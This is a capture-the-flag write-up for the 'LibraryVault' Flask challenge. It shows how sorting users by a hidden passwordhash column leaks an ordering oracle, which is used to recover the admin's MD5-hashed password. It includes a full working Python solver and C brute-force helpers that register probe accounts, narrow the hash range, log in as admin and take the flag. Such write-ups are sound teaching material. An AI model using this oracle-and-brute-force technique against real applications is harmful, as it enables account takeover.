# LibraryVault — web (id 111, docker)

> The Head Librarian swears the vault is airtight  
> **Author:** Sh3rl0ck  
> **Type:** docker  
> **Provided file:** `LibraryVault.zip` (full Flask source code)

LibraryVault is a small Flask book-catalogue app with an `admin` account. The flag is read by the `/admin` route:

```python
with open(current_app.config["FLAG_PATH"]) as f:
    flag = f.read().strip()
```

Only a user whose Flask session has `username == "admin"` can access that route. The full source code is provided, so we can look for a logic flaw rather than an obscure component.

## A Flask catalogue and an admin with a random password

At startup, `setup_db.py` creates an `admin` user with a random password of the form `EMP-#########`, i.e. the prefix `EMP-` followed by 9 digits, stored as an MD5 hash:

```python
("admin", hashlib.md5(f"EMP-{secrets.randbelow(10**9):09d}".encode()).hexdigest())
```

The password space therefore has `10^9` possibilities, about 30 bits. That is far too much for online brute force: `/login` limits attempts to one every 5 seconds per IP. On the other hand, `/api/register` lets us create as many accounts as we want, as long as the password meets the policy (at least 8 characters, one uppercase letter, one digit). That contrast between the two routes is what we are going to exploit.

## The catalogue API and sorting by passwordhash

The interesting part is in `/api/catalog`:

```python
@api_bp.route("/catalog")
def catalog():
    table = request.args.get("table", "books")
    sort  = request.args.get("sort",  "year")
    if not _IDENT.match(table) or not _IDENT.match(sort):
        return jsonify({"error": "invalid parameters"}), 400
    ...
    if sort not in table_columns(conn, table):
        return jsonify({"error": "invalid sort"}), 400
    ...
    result = catalog_query(conn, table, sort, ...)
```

Then in `catalog_query`:

```python
rows = conn.execute(
    f"SELECT * FROM {table} {clause} ORDER BY {sort} ASC", params
).fetchall()
cfg = conn.execute("SELECT exposecols FROM apimeta WHERE tablename=?", (table,)).fetchone()
if cfg:
    expose = set(cfg["exposecols"].split(","))
    return [{k: v for k, v in dict(r).items() if k in expose} for r in rows]
```

For `table=users`, `apimeta` says `exposecols = "id,username"`. The `passwordhash` field is never returned in the JSON. However, the `sort` validation accepts any existing column of the table, including `passwordhash`. The request:

```bash
curl -k 'https://<instance>/api/catalog?table=users&sort=passwordhash'
```

simply replies:

```json
[{"id":1,"username":"admin"},{"id":2,"username":"..."}, ...]
```

The order of users is sorted by ascending `passwordhash`, even though the hashes are hidden. This is an ordering oracle: by creating users with passwords we choose, and therefore whose MD5 we know, we can position the admin's hash relative to ours. Since SQLite sorts the MD5 hex string, this amounts to a lexicographic comparison, equivalent to a numeric comparison over 128 bits.

## An ordering oracle over 128 bits

Let `N = 10^9` be the size of the password space `EMP-000000000` … `EMP-999999999`. We maintain an open interval `(lo, hi)` in the 128-bit MD5 hash space that is supposed to contain the admin's hash `T`. Initially `lo = 0` and `hi = 2^128 - 1`, and the expected number of candidates from the `EMP-#########` space inside the interval is `expected = N * (hi - lo) / 2^128`. It starts around `10^9`; each binary-search step roughly halves it.

At each round:

1. We look for a valid probe password of the form `A1` followed by 12 digits whose MD5 `H` falls strictly inside `(lo, hi)`. The search is done by the multi-threaded C program `probe_find`, which walks the `A1` + 12-digit space, computes MD5s with an optimized implementation and stops at the first hash inside the interval.
2. We register a user with that probe password via `POST /api/register`.
3. We query `/api/catalog?table=users&sort=passwordhash`. If `admin` appears before the probe, then `T < H` and we set `hi = H`; otherwise `T > H` and we set `lo = H`. The two password spaces (probes `A1...` and passwords `EMP-...`) are disjoint, so equality is impossible and the strict comparison is safe.
4. We repeat until the interval contains on average about 24 `EMP-#########` candidates.

The state `(lo, hi)` is saved to `libvault_state.json` after each round, which lets the script resume after a network drop. The Python orchestrator `solve.py` uses `requests` with `verify=False` and a retry loop to tolerate transient instance errors, and generates a random prefix for probe usernames to avoid collisions.

## One exhaustive pass over EMP-#########

Once the interval is small enough, we run `scan_target`, which walks the `10^9` passwords `EMP-#########` on four threads and prints every one whose MD5 falls inside `(lo, hi)`. The performance trick is in `md5fast.h`: password strings have a fixed length of 13 bytes, so a single MD5 block is enough, with the padding inserted directly into `M[3]` (`0x8000`) and the 104-bit length in `M[14]`. There is no need to rebuild the padding on every try.

In our run, the final interval contained 19 candidates. The full pass takes about a minute with optimized multi-threaded C. The script verifies each returned line by recomputing its MD5 with Python's `hashlib`, ensuring the parser and the C tool agree.

## Breaking ties with SQLite

All that remains is to identify which of the 19 candidates is the real password. We register each of them as a user, with a distinct username. SQLite breaks ties by ascending `rowid`. Since `admin` has `id=1`, it always appears before any other user with the same hash. In the sorted list filtered to `admin` plus the 19 candidates, the number of candidates placed before `admin` is therefore exactly the number of hashes strictly below `T`, i.e. the index of the real hash in the sorted candidate list:

```text
[*] filtered order: ['cd...0', 'cd...1', ..., admin at index 15, ...]
[+] admin password = EMP-472847481
[+] logged in as admin -> /admin
[+] FLAG: shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}
```

Once the password is found, `solve.py` logs in through `/login` while handling HTTP 429 responses (rate limit: wait 6 seconds and retry), gets the admin session cookie via the 302 redirect, then requests `/admin`. The page returns HTTP 200 with 16,975 bytes and contains the flag, which is extracted with a regex and saved to `libvault_flag.txt`.

## The complete script

The Python orchestrator automatically compiles `probe_find` and `scan_target` if they are missing, from the C sources in the same directory. The base URL can be overridden with the `LV_BASE` environment variable or by passing it as the first argument, and the candidate target with `LV_C` (default 24).

```python
#!/usr/bin/env python3
"""LibraryVault solver: exploit the ORDER BY passwordhash side channel.

The catalog API hides the passwordhash column but lets us sort users by it.
By registering users with known passwords we get comparisons between the
admin's unknown MD5 hash and known MD5 hashes.  We narrow the admin hash to an
interval containing a handful of candidates from the EMP-######### space,
brute-force that space once for hashes inside the interval, register those
candidate passwords as users, and read the tie position of admin to find the
exact password.  No flag is submitted anywhere.
"""
import hashlib, json, os, re, secrets, subprocess, sys, time
import requests, urllib3
urllib3.disable_warnings()

HERE = os.path.dirname(os.path.abspath(__file__))
BASE = os.environ.get("LV_BASE") or (sys.argv[1] if len(sys.argv) > 1 else "https://1lkaqxuuwmitbnf20mho5f-web-libraryvault.instances.bsides.shellmates.club")
for _tool, _src in (("probe_find", "probe_find.c"), ("scan_target", "scan_target.c")):
    if not os.path.exists(os.path.join(HERE, _tool)):
        import subprocess as _sp
        _sp.check_call(["gcc", "-O3", "-march=native", "-pthread", os.path.join(HERE, _src), "-o", os.path.join(HERE, _tool)])
C_TARGET = float(os.environ.get("LV_C", "24"))
N = 10**9
FULL = 1 << 128

s = requests.Session(); s.verify = False
rand = secrets.token_hex(3)
STATE = os.path.join(HERE, "libvault_state.json")

def request_retry(method, path, **kw):
    last = None
    for attempt in range(8):
        try:
            r = s.request(method, BASE + path, timeout=15, **kw)
            return r
        except Exception as exc:
            last = exc
            time.sleep(0.5 * (attempt + 1))
    raise last

def reg(username, password):
    r = request_retry("POST", "/api/register", json={"username": username, "password": password})
    if r.status_code == 409:
        return False
    if r.status_code != 200:
        raise RuntimeError(f"register {username}: {r.status_code} {r.text}")
    return True

def sorted_users():
    r = request_retry("GET", "/api/catalog", params={"table": "users", "sort": "passwordhash"})
    r.raise_for_status()
    return r.json()

def pos(users, name):
    for i, row in enumerate(users):
        if row["username"] == name:
            return i
    return None

probe_idx = 0
if os.environ.get("LV_LO") and os.environ.get("LV_HI"):
    lo = int(os.environ["LV_LO"], 16); hi = int(os.environ["LV_HI"], 16)
elif os.path.exists(STATE):
    st = json.load(open(STATE)); lo = int(st["lo"], 16); hi = int(st["hi"], 16)
else:
    lo = 0; hi = FULL - 1
expected = N * (hi - lo) / FULL
print(f"[*] start interval [{lo:032x}, {hi:032x}] expected {expected:.2f}")

print(f"[*] initial candidates expected: {expected:.1f}")

while expected > C_TARGET:
    probe_idx += 1
    lo_h = f"{lo:032x}"; hi_h = f"{hi:032x}"
    t0 = time.time()
    out = subprocess.check_output([os.path.join(HERE, "probe_find"), lo_h, hi_h]).decode().strip()
    probe_pw, probe_hash = out.split()
    verify = hashlib.md5(probe_pw.encode()).hexdigest()
    assert verify == probe_hash, (verify, probe_hash)
    assert lo < int(probe_hash, 16) < hi, "probe outside interval"
    print(f"[*] round {probe_idx}: probe {probe_pw} -> {probe_hash} (search {time.time()-t0:.1f}s)")
    uname = f"pr{rand}{probe_idx}"
    reg(uname, probe_pw)
    users = sorted_users()
    pa, pp = pos(users, "admin"), pos(users, uname)
    assert pa is not None and pp is not None
    if pa < pp:
        # admin (id 1) sorts before probe -> T <= probe_hash; password spaces
        # are disjoint so T < probe_hash.
        hi = int(probe_hash, 16)
        side = "<"
    else:
        lo = int(probe_hash, 16)
        side = ">"
    expected = N * (hi - lo) / FULL
    json.dump({"lo": f"{lo:032x}", "hi": f"{hi:032x}"}, open(STATE, "w"))
    print(f"    admin {side} probe; interval [{lo:032x}, {hi:032x}] expected candidates ~{expected:.2f}")

lo_h = f"{lo:032x}"; hi_h = f"{hi:032x}"
print(f"[*] brute-forcing all {N} EMP-######## passwords in ({lo_h}, {hi_h}) ...")
t0 = time.time()
scan = subprocess.run([os.path.join(HERE, "scan_target"), lo_h, hi_h],
                      capture_output=True, text=True)
print(scan.stderr.strip())
cands = []
for line in scan.stdout.strip().splitlines():
    pw, h = line.split()
    assert hashlib.md5(pw.encode()).hexdigest() == h
    assert lo < int(h, 16) < hi
    cands.append((h, pw))
cands.sort()
print(f"[*] scan {time.time()-t0:.1f}s; {len(cands)} candidate(s):")
for h, pw in cands:
    print("   ", pw, h)

# Register each candidate password; its rowid is greater than admin's id=1, so
# SQLite's rowid-ordered tie break puts admin first among equal hashes.  The
# number of candidate rows before admin is the index of the real hash.
unames = []
for i, (h, pw) in enumerate(cands):
    uname = f"cd{rand}{i}"
    reg(uname, pw)
    unames.append(uname)
users = sorted_users()
filtered = [row["username"] for row in users if row["username"] in ("admin",) or row["username"] in set(unames)]
admin_idx = filtered.index("admin")
print(f"[*] filtered order: {filtered[:10]} ... admin at index {admin_idx}")
order_idx = admin_idx  # candidates before admin = hashes strictly below T
assert 0 <= order_idx < len(cands), (order_idx, len(cands))
answer = cands[order_idx][1]
print(f"[+] admin password = {answer}")

# Login and fetch /admin
for attempt in range(8):
    r = request_retry("POST", "/login", data={"username": "admin", "password": answer}, allow_redirects=False)
    if r.status_code == 429:
        print("[*] login rate-limited, waiting 6s")
        time.sleep(6)
        continue
    if r.status_code == 302:
        print("[+] logged in as admin ->", r.headers.get("location"))
        break
    print("[!] login failed status", r.status_code)
    time.sleep(6)
else:
    raise SystemExit("could not log in")

r = request_retry("GET", "/admin")
print("[*] /admin", r.status_code, len(r.text))
m = re.search(r"shellmates\{[^}]+\}", r.text)
print("[+] FLAG:", m.group(0) if m else "NOT FOUND")
if m:
    open(os.path.join(HERE, "libvault_flag.txt"), "w").write(m.group(0) + "\n")
```

## The C helpers

The two C binaries called by the script are built from the following sources, also in `challenges/web/libraryvault/`. `md5fast.h` contains a single-block MD5 implementation specialized for 13- and 14-byte strings, returning the hash in the byte order expected for a lexicographic comparison.

`probe_find.c` finds an `A1` + 12-digit password whose hash falls strictly between `lo` and `hi`:

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <pthread.h>
#include <stdatomic.h>
#include <time.h>
#include "md5fast.h"

typedef struct { uint32_t k[4]; } Key;
static Key LO, HI;
static atomic_int found = 0;
static char found_pw[32];
static Key found_hash;

static int parse_key(const char *s, Key *k){
    char part[9];
    for(int i=0;i<4;i++){ memcpy(part,s+i*8,8); part[8]=0; k->k[i]=(uint32_t)strtoul(part,NULL,16); }
    return 0;
}
static int key_in(const Key *x){ // strict between LO and HI
    for(int i=0;i<4;i++){
        if(x->k[i] < LO.k[i]) return 0;
        if(x->k[i] > LO.k[i]) break;
        if(i==3) return 0; // equal LO
    }
    for(int i=0;i<4;i++){
        if(x->k[i] > HI.k[i]) return 0;
        if(x->k[i] < HI.k[i]) break;
        if(i==3) return 0; // equal HI
    }
    return 1;
}
static void digits_from_u64(uint8_t *d, uint64_t v){ // 12 digits at d[2..13]
    for(int i=13;i>=2;i--){ d[i]='0'+v%10; v/=10; }
}
static int inc12(uint8_t *d){ // increment d[2..13], return 0 on overflow
    for(int i=13;i>=2;i--){ if(d[i]<'9'){d[i]++; return 1;} d[i]='0'; }
    return 0;
}
typedef struct { uint8_t buf[14]; uint64_t start; uint64_t count; long tries; } Arg;
static void *worker(void *vp){
    Arg *a=(Arg*)vp;
    a->buf[0]='A'; a->buf[1]='1';
    digits_from_u64(a->buf,a->start);
    Key k;
    uint32_t M[16]={0};
    for(uint64_t i=0;i<a->count;i++){
        if((i & 0x3ff)==0 && atomic_load_explicit(&found,memory_order_relaxed)) break;
        // compute md5_14
        md5_14(a->buf,k.k);
        if(key_in(&k)){
            if(!atomic_exchange(&found,1)){
                memcpy(found_pw,a->buf,14); found_pw[14]=0; found_hash=k;
            }
            break;
        }
        a->tries++;
        if(!inc12(a->buf)) break;
    }
    return NULL;
}
int main(int argc,char**argv){
    if(argc<3){fprintf(stderr,"usage: %s lo_hex hi_hex\n",argv[0]);return 1;}
    parse_key(argv[1],&LO); parse_key(argv[2],&HI);
    uint64_t total=1000000000000ULL; // 10^12
    pthread_t th[4]; Arg args[4];
    for(int t=0;t<4;t++){
        args[t].start=(total/4)*t;
        args[t].count=total/4;
        args[t].tries=0;
        pthread_create(&th[t],NULL,worker,&args[t]);
    }
    for(int t=0;t<4;t++) pthread_join(th[t],NULL);
    if(found){
        printf("%.*s %08x%08x%08x%08x\n",14,found_pw,found_hash.k[0],found_hash.k[1],found_hash.k[2],found_hash.k[3]);
    } else {
        fprintf(stderr,"not found\n"); return 2;
    }
    return 0;
}
```

`scan_target.c` walks the `10^9` passwords `EMP-#########` and prints every one inside the interval:

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <pthread.h>
#include <time.h>
#include "md5fast.h"

typedef struct { uint32_t k[4]; } Key;
static Key LO, HI;
static void parse_key(const char *s, Key *k){
    char part[9];
    for(int i=0;i<4;i++){ memcpy(part,s+i*8,8); part[8]=0; k->k[i]=(uint32_t)strtoul(part,NULL,16); }
}
static int key_in(const Key *x){
    for(int i=0;i<4;i++){ if(x->k[i] < LO.k[i]) return 0; if(x->k[i] > LO.k[i]) break; if(i==3) return 0; }
    for(int i=0;i<4;i++){ if(x->k[i] > HI.k[i]) return 0; if(x->k[i] < HI.k[i]) break; if(i==3) return 0; }
    return 1;
}
typedef struct { int tid; uint64_t start; uint64_t count; } Arg;
static pthread_mutex_t outlock = PTHREAD_MUTEX_INITIALIZER;
static long total_found=0;
static void *worker(void *vp){
    Arg *a=(Arg*)vp;
    uint8_t buf[13]; memcpy(buf,"EMP-",4);
    uint64_t v=a->start;
    for(int i=12;i>=4;i--){ buf[i]='0'+v%10; v/=10; }
    Key k;
    for(uint64_t i=0;i<a->count;i++){
        md5_13(buf,k.k);
        if(key_in(&k)){
            pthread_mutex_lock(&outlock);
            char pw[16]; memcpy(pw,buf,13); pw[13]=0;
            printf("%s %08x%08x%08x%08x\n",pw, k.k[0],k.k[1],k.k[2],k.k[3]);
            fflush(stdout);
            total_found++;
            pthread_mutex_unlock(&outlock);
        }
        // increment 9 digits buf[4..12]
        for(int j=12;j>=4;j--){ if(buf[j]<'9'){buf[j]++;break;} buf[j]='0'; }
    }
    return NULL;
}
int main(int argc,char**argv){
    if(argc<3){fprintf(stderr,"usage: %s lo_hex hi_hex\n",argv[0]);return 1;}
    parse_key(argv[1],&LO); parse_key(argv[2],&HI);
    // fix bug: worker output line replace with proper
    uint64_t N=1000000000ULL; if(argc>3) N=strtoull(argv[3],NULL,10);
    pthread_t th[4]; Arg args[4];
    struct timespec t0,t1; clock_gettime(CLOCK_MONOTONIC,&t0);
    for(int t=0;t<4;t++){
        args[t].tid=t; args[t].start=(N/4)*t; args[t].count=N/4;
        pthread_create(&th[t],NULL,worker,&args[t]);
    }
    for(int t=0;t<4;t++) pthread_join(th[t],NULL);
    clock_gettime(CLOCK_MONOTONIC,&t1);
    double dt=(t1.tv_sec-t0.tv_sec)+(t1.tv_nsec-t0.tv_nsec)/1e9;
    fprintf(stderr,"done %.2fs found=%ld\n",dt,total_found);
    return 0;
}
```

And `md5fast.h`, the compact MD5 implementation used by both tools:

```c
#ifndef MD5FAST_H
#define MD5FAST_H
#include <stdint.h>
#include <string.h>

#define F(x,y,z) (((x)&(y)) | ((~x)&(z)))
#define G(x,y,z) (((x)&(z)) | ((y)&(~z)))
#define H(x,y,z) ((x)^(y)^(z))
#define I(x,y,z) ((y)^((x)|(~z)))
#define ROTL(x,n) (((x)<<(n))|((x)>>(32-(n))))
#define STEP(f,a,b,c,d,x,t,s) do{ (a)+=f(b,c,d)+x+(uint32_t)(t); (a)=ROTL(a,s); (a)+=(b);}while(0)

static inline void md5_block(const uint32_t M[16], uint32_t out[4]){
    uint32_t a=0x67452301,b=0xefcdab89,c=0x98badcfe,d=0x10325476;
    STEP(F,a,b,c,d,M[0],0xd76aa478,7);
    STEP(F,d,a,b,c,M[1],0xe8c7b756,12);
    STEP(F,c,d,a,b,M[2],0x242070db,17);
    STEP(F,b,c,d,a,M[3],0xc1bdceee,22);
    STEP(F,a,b,c,d,M[4],0xf57c0faf,7);
    STEP(F,d,a,b,c,M[5],0x4787c62a,12);
    STEP(F,c,d,a,b,M[6],0xa8304613,17);
    STEP(F,b,c,d,a,M[7],0xfd469501,22);
    STEP(F,a,b,c,d,M[8],0x698098d8,7);
    STEP(F,d,a,b,c,M[9],0x8b44f7af,12);
    STEP(F,c,d,a,b,M[10],0xffff5bb1,17);
    STEP(F,b,c,d,a,M[11],0x895cd7be,22);
    STEP(F,a,b,c,d,M[12],0x6b901122,7);
    STEP(F,d,a,b,c,M[13],0xfd987193,12);
    STEP(F,c,d,a,b,M[14],0xa679438e,17);
    STEP(F,b,c,d,a,M[15],0x49b40821,22);
    STEP(G,a,b,c,d,M[1],0xf61e2562,5);
    STEP(G,d,a,b,c,M[6],0xc040b340,9);
    STEP(G,c,d,a,b,M[11],0x265e5a51,14);
    STEP(G,b,c,d,a,M[0],0xe9b6c7aa,20);
    STEP(G,a,b,c,d,M[5],0xd62f105d,5);
    STEP(G,d,a,b,c,M[10],0x02441453,9);
    STEP(G,c,d,a,b,M[15],0xd8a1e681,14);
    STEP(G,b,c,d,a,M[4],0xe7d3fbc8,20);
    STEP(G,a,b,c,d,M[9],0x21e1cde6,5);
    STEP(G,d,a,b,c,M[14],0xc33707d6,9);
    STEP(G,c,d,a,b,M[3],0xf4d50d87,14);
    STEP(G,b,c,d,a,M[8],0x455a14ed,20);
    STEP(G,a,b,c,d,M[13],0xa9e3e905,5);
    STEP(G,d,a,b,c,M[2],0xfcefa3f8,9);
    STEP(G,c,d,a,b,M[7],0x676f02d9,14);
    STEP(G,b,c,d,a,M[12],0x8d2a4c8a,20);
    STEP(H,a,b,c,d,M[5],0xfffa3942,4);
    STEP(H,d,a,b,c,M[8],0x8771f681,11);
    STEP(H,c,d,a,b,M[11],0x6d9d6122,16);
    STEP(H,b,c,d,a,M[14],0xfde5380c,23);
    STEP(H,a,b,c,d,M[1],0xa4beea44,4);
    STEP(H,d,a,b,c,M[4],0x4bdecfa9,11);
    STEP(H,c,d,a,b,M[7],0xf6bb4b60,16);
    STEP(H,b,c,d,a,M[10],0xbebfbc70,23);
    STEP(H,a,b,c,d,M[13],0x289b7ec6,4);
    STEP(H,d,a,b,c,M[0],0xeaa127fa,11);
    STEP(H,c,d,a,b,M[3],0xd4ef3085,16);
    STEP(H,b,c,d,a,M[6],0x04881d05,23);
    STEP(H,a,b,c,d,M[9],0xd9d4d039,4);
    STEP(H,d,a,b,c,M[12],0xe6db99e5,11);
    STEP(H,c,d,a,b,M[15],0x1fa27cf8,16);
    STEP(H,b,c,d,a,M[2],0xc4ac5665,23);
    STEP(I,a,b,c,d,M[0],0xf4292244,6);
    STEP(I,d,a,b,c,M[7],0x432aff97,10);
    STEP(I,c,d,a,b,M[14],0xab9423a7,15);
    STEP(I,b,c,d,a,M[5],0xfc93a039,21);
    STEP(I,a,b,c,d,M[12],0x655b59c3,6);
    STEP(I,d,a,b,c,M[3],0x8f0ccc92,10);
    STEP(I,c,d,a,b,M[10],0xffeff47d,15);
    STEP(I,b,c,d,a,M[1],0x85845dd1,21);
    STEP(I,a,b,c,d,M[8],0x6fa87e4f,6);
    STEP(I,d,a,b,c,M[15],0xfe2ce6e0,10);
    STEP(I,c,d,a,b,M[6],0xa3014314,15);
    STEP(I,b,c,d,a,M[13],0x4e0811a1,21);
    STEP(I,a,b,c,d,M[4],0xf7537e82,6);
    STEP(I,d,a,b,c,M[11],0xbd3af235,10);
    STEP(I,c,d,a,b,M[2],0x2ad7d2bb,15);
    STEP(I,b,c,d,a,M[9],0xeb86d391,21);
    out[0]=a+0x67452301; out[1]=b+0xefcdab89; out[2]=c+0x98badcfe; out[3]=d+0x10325476;
}

static inline void md5_13(const uint8_t *buf, uint32_t key[4]){
    uint32_t M[16]={0};
    memcpy(&M[0],buf,4); memcpy(&M[1],buf+4,4); memcpy(&M[2],buf+8,4);
    M[3]=(uint32_t)buf[12] | 0x8000u;
    M[14]=104;
    uint32_t o[4]; md5_block(M,o);
    key[0]=__builtin_bswap32(o[0]); key[1]=__builtin_bswap32(o[1]);
    key[2]=__builtin_bswap32(o[2]); key[3]=__builtin_bswap32(o[3]);
}

static inline void md5_14(const uint8_t *buf, uint32_t key[4]){
    uint32_t M[16]={0};
    memcpy(&M[0],buf,4); memcpy(&M[1],buf+4,4); memcpy(&M[2],buf+8,4);
    M[3]=(uint32_t)buf[12] | ((uint32_t)buf[13]<<8) | 0x800000u;
    M[14]=112;
    uint32_t o[4]; md5_block(M,o);
    key[0]=__builtin_bswap32(o[0]); key[1]=__builtin_bswap32(o[1]);
    key[2]=__builtin_bswap32(o[2]); key[3]=__builtin_bswap32(o[3]);
}
#endif
```

## The flag

```text
shellmates{s0rt3d_by_h4sh_l34ks_th3_h34d_l1br4r14n}
```

The flag was verified by actually logging in as `admin` and fetching `/admin` (HTTP 200, 16,975 bytes).
